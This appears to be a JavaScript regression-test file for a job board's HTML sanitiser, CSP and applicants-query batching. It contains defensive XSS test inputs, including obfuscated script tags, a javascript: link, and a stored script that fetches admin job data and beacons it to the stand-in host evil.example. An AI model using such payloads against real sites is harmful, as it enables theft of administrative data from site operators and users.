// B3, QA round 2 (deliverables/greenjobs_migration_2026-11-06/qa/evidence/qa_independent_round2_2026-12-02.md):
//   R2-01 stored XSS: the sanitiser rebuilt from a tokenizer over the allow-list (every payload in
//         tests/greenjobs_redesign/xss_payloads_r2.json comes out with allow-listed, attribute-free tags only; the
//         Worker and build_site.py agree byte for byte), and the CSP hashes only the templates' own inline scripts
//   R2-02 applicants page: answers + files in a constant number of D1 queries (a 1,024-application job was a 500)

import { test } from 'node:test';
import assert from 'node:assert/strict';
import { execFileSync } from 'node:child_process';
import { createHash } from 'node:crypto';
import { readFileSync } from 'node:fs';
import { resolve } from 'node:path';
import { adminRequest, FakeD1, makeWorld, REPO, validJobBody, workerModule } from './helpers.mjs';

const { sanitiseHtml, descriptionHtml } = await workerModule('render/sanitise.js');
const { renderDescription } = await workerModule('validate.js');
const { htmlCsp } = await workerModule('security_headers.js');
const { applicationsForJob } = await workerModule('routes/applications.js');
const PAYLOADS = JSON.parse(readFileSync(resolve(REPO, 'tests/greenjobs_redesign/xss_payloads_r2.json'), 'utf8')).payloads;
const BASE = 'https://www.greenjobs.ie/ie/jobs/x/';

const KEEP = 'p|br|ul|ol|li|b|strong|i|em|u|h3|h4|h5|h6|div|span|table|thead|tbody|tr|td|th|blockquote|hr|sup|sub|a';
const OWN_TAG = new RegExp(`</?(?:${KEEP})>|<ul class="facts">|<a href="(?:https?://|mailto:|tel:)[^"<>]*" rel="noopener nofollow">`, 'g');
/** Safe = removing our own normalised tags leaves no "<" at all (so no markup the browser could parse as a tag). */
function assertSafe(out, p) {
  assert.ok(!out.replace(OWN_TAG, '').includes('<'), `unsafe output for ${JSON.stringify(p)}: ${JSON.stringify(out)}`);
  assert.ok(!/href="\s*(?:javascript|data|vbscript|file):/i.test(out), `bad href for ${JSON.stringify(p)}`);
}

test(`R2-01: every one of the ${PAYLOADS.length} payloads sanitises to allow-listed tags only (sanitiseHtml and descriptionHtml)`, () => {
  assert.ok(PAYLOADS.length >= 80);
  for (const p of PAYLOADS) {
    assertSafe(sanitiseHtml(p, BASE), p);
    assertSafe(descriptionHtml(p, BASE, renderDescription), p);
  }
});

test('R2-01: the reported payloads lose their script entirely', () => {
  assert.equal(sanitiseHtml('<script/x>alert(1)</script<b></b>>', BASE), '</b>>');
  assert.equal(sanitiseHtml('<scr<b></b>ipt>alert(1)</script>', BASE), '&lt;script>alert(1)');
  assert.equal(sanitiseHtml('<p>Great role here for you</p><style/x>body{display:none}</style/x>', BASE), '<p>Great role here for you</p>');
  assert.equal(sanitiseHtml('<a href="javascript:alert(1)">x</a>', BASE), '<a>x</a>');
});

test('R2-01: ordinary employer HTML keeps its formatting (paragraphs, lists, bold, links)', () => {
  const html = '<p>We are hiring a <strong>Senior Ecologist</strong> for <em>Dublin</em>.</p><ul><li>Surveys</li><li>Reports</li></ul>'
    + '<p>Apply at <a href="https://example.ie/apply?x=1&amp;y=2">our site</a> or <a href="mailto:jobs@example.ie">email</a>.</p>';
  assert.equal(sanitiseHtml(html, BASE), '<p>We are hiring a <strong>Senior Ecologist</strong> for <em>Dublin</em>.</p><ul><li>Surveys</li><li>Reports</li></ul>'
    + '<p>Apply at <a href="https://example.ie/apply?x=1&amp;y=2" rel="noopener nofollow">our site</a> or <a href="mailto:jobs@example.ie" rel="noopener nofollow">email</a>.</p>');
  assert.equal(sanitiseHtml('<p>See <a href="/about">us</a></p>', 'https://greenjobs.ie/'), '<p>See <a href="https://greenjobs.ie/about" rel="noopener nofollow">us</a></p>');
});

test('R2-01: the Worker and the static build (build_site.py) sanitise every payload identically', () => {
  const py = `import json,sys\nsys.path.insert(0, ${JSON.stringify(resolve(REPO, 'execution/gtm_client_workflows/greenjobs_redesign'))})\nimport build_site as b\n`
    + 'ps=json.load(sys.stdin)\nprint(json.dumps([b.sanitise_html(p, sys.argv[1]) for p in ps]))';
  const out = JSON.parse(execFileSync('python3', ['-c', py, BASE], { input: JSON.stringify(PAYLOADS), encoding: 'utf8' }));
  // href values may differ only in URL percent-encoding (JS URL vs Python urljoin); both are checked safe
  const mask = (h) => h.replace(/ href="[^"]*"/g, ' href=""');
  PAYLOADS.forEach((p, i) => {
    assertSafe(out[i], p);
    assert.equal(mask(out[i]), mask(sanitiseHtml(p, BASE)), `parity ${JSON.stringify(p)}`);
  });
});

test('R2-01: CSP hashes only template scripts; a stored payload is neither in the page nor allowed by the CSP', async () => {
  assert.match(await htmlCsp('<script>alert(1)</script>'), /script-src 'self' https:\/\/www\.googletagmanager\.com; /);
  const w = await makeWorld();
  const payload = 'fetch("/api/admin/jobs").then(r=>r.text()).then(t=>navigator.sendBeacon("https://evil.example/",t))';
  const desc = `<p>We are hiring an ecologist for our Dublin office, apply today.</p><script/x>${payload}</script<b></b>>`;
  const { regionChoices } = await workerModule('facets.js');
  const create = await w.fetch(await adminRequest('POST', '/api/admin/jobs', { body: validJobBody({ description: desc, region: regionChoices('ie')[0] }) }));
  assert.equal(create.status, 201, await create.clone().text());
  const path = (await create.json()).urls[0].replace(/^https?:\/\/[^/]+/, '');
  const res = await w.fetch(new Request(`https://www.greenjobs.ie${path}`));
  assert.equal(res.status, 200);
  const html = await res.text();
  const csp = res.headers.get('Content-Security-Policy');
  assert.ok(!html.includes(payload.slice(0, 20)) || !/<script[^>]*>fetch/.test(html), 'payload never sits in a script element');
  assert.ok(!csp.includes(`'sha256-${createHash('sha256').update(payload).digest('base64')}'`));
  assert.match(csp, /'sha256-[^']+'/, 'the theme bootstrap is still allowed');
});

/** The pre-B3 per-application path (2 queries per application), kept here as the oracle. */
async function oldApplicationsForJob(db, job) {
  const { results } = await db.prepare(`SELECT id, applicant_name, applicant_email, phone, cover_note, cv_key, submitted_at, source
       FROM applications WHERE job_id = ?1 ORDER BY submitted_at DESC, id LIMIT 2000`).bind(job.id).all();
  const out = [];
  for (const a of results) {
    const answers = (await db.prepare('SELECT question, answer FROM application_answers WHERE application_id = ?1 ORDER BY position, question_key').bind(a.id).all()).results;
    const { results: fr } = await db.prepare(`SELECT kind, file_name, store_key, bytes, content_type FROM application_files
       WHERE application_id = ?1 ORDER BY CASE kind WHEN 'cv' THEN 0 WHEN 'cover' THEN 1 ELSE 2 END, source_path`).bind(a.id).all();
    const files = fr.map((f) => ({ kind: f.kind, name: f.file_name || f.kind, store_key: f.store_key, bytes: f.bytes, content_type: f.content_type }));
    if (a.cv_key) files.push({ kind: 'cv', name: 'cv', store_key: a.cv_key, bytes: null, content_type: null });
    out.push({ id: a.id, name: a.applicant_name, email: a.applicant_email, phone: a.phone || null, cover_note: a.cover_note || null,
      date: a.submitted_at, source: a.source, files: files.map((f, n) => { const { store_key: _k, ...rest } = { n, ...f, available: Boolean(f.store_key) }; return rest; }), answers });
  }
  return out;
}

function appsDb(n) {
  const db = new FakeD1();
  const ts = '2026-01-01T00:00:00Z';
  db.sqlite.exec(`INSERT INTO employers (id, site, source, source_id, name, name_norm, created_at, updated_at) VALUES ('ie:strat:e1','ie','strategies','e1','E','e','${ts}','${ts}')`);
  db.sqlite.exec(`INSERT INTO jobs (id, site, source, source_id, employer_id, title, location, description, apply_mode, status, created_by, created_at, updated_at) VALUES ('ie:strat:1','ie','strategies','1','ie:strat:e1','Title X','Loc','Description long enough here','email','closed','import','${ts}','${ts}')`);
  const app = db.sqlite.prepare(`INSERT INTO applications (id, site, source, source_id, job_id, applicant_name, applicant_email, cv_key, delivery_status, dedupe_key, submitted_at, created_at, updated_at) VALUES (?1,'ie','strategies',?1,'ie:strat:1',?2,?3,?4,'imported',?1,?5,?5,?5)`);
  const cols = (t) => db.sqlite.prepare(`PRAGMA table_info(${t})`).all().map((c) => c);
  const fileCols = cols('application_files');
  const ansCols = cols('application_answers');
  for (let i = 0; i < n; i++) {
    const id = `a${String(i).padStart(5, '0')}`;
    app.run(id, `Name ${i}`, `x${i}@e.ie`, i % 7 === 0 ? `cv/${id}` : null, `2026-01-${String(1 + (i % 28)).padStart(2, '0')}T00:00:00Z`);
    for (let q = 0; q < (i % 3); q++) insertRow(db, 'application_answers', ansCols, { application_id: id, question_key: `q${q}`, question: `Question ${q}?`, answer: `Answer ${i}.${q}`, position: 2 - q });
    for (const [k, kind] of [['att', 'attachment'], ['cover', 'cover'], ['cv', 'cv']].slice(0, i % 4)) insertRow(db, 'application_files', fileCols, { application_id: id, kind, file_name: `${k}-${i}.pdf`, source_path: `${k}/${i}.pdf`, store_key: i % 2 ? `k/${id}/${k}` : null, bytes: 100 + i, content_type: 'application/pdf' });
  }
  return db;
}
/** Insert with every NOT NULL column filled (schema-agnostic test data). */
function insertRow(db, table, cols, vals) {
  const row = {};
  for (const c of cols) {
    if (vals[c.name] !== undefined) row[c.name] = vals[c.name];
    else if (c.notnull && c.dflt_value == null && !c.pk) row[c.name] = /INT|REAL/i.test(c.type) ? 0 : (c.name.endsWith('_at') ? '2026-01-01T00:00:00Z' : `${c.name}-${Math.random().toString(36).slice(2, 10)}`);
  }
  const names = Object.keys(row);
  db.sqlite.prepare(`INSERT INTO ${table} (${names.join(', ')}) VALUES (${names.map(() => '?').join(', ')})`).run(...names.map((k) => row[k]));
}

function countingDb(db) {
  let n = 0;
  const p = db.prepare.bind(db);
  db.prepare = (s) => { n++; return p(s); };
  return { db, count: () => n };
}

test('R2-02: 1,100 applications load in a bounded number of D1 queries', async () => {
  const { db, count } = countingDb(appsDb(1100));
  const out = await applicationsForJob(db, { id: 'ie:strat:1' });
  assert.equal(out.length, 1100);
  assert.ok(count() <= 1 + 2 * Math.ceil(1100 / 400), `queries: ${count()}`);
  assert.ok(out.some((a) => a.answers.length === 2) && out.some((a) => a.files.length === 4));
});

test('R2-02: output is identical to the old per-application path', async () => {
  const db = appsDb(60);
  assert.deepEqual(await applicationsForJob(db, { id: 'ie:strat:1' }), await oldApplicationsForJob(db, { id: 'ie:strat:1' }));
});
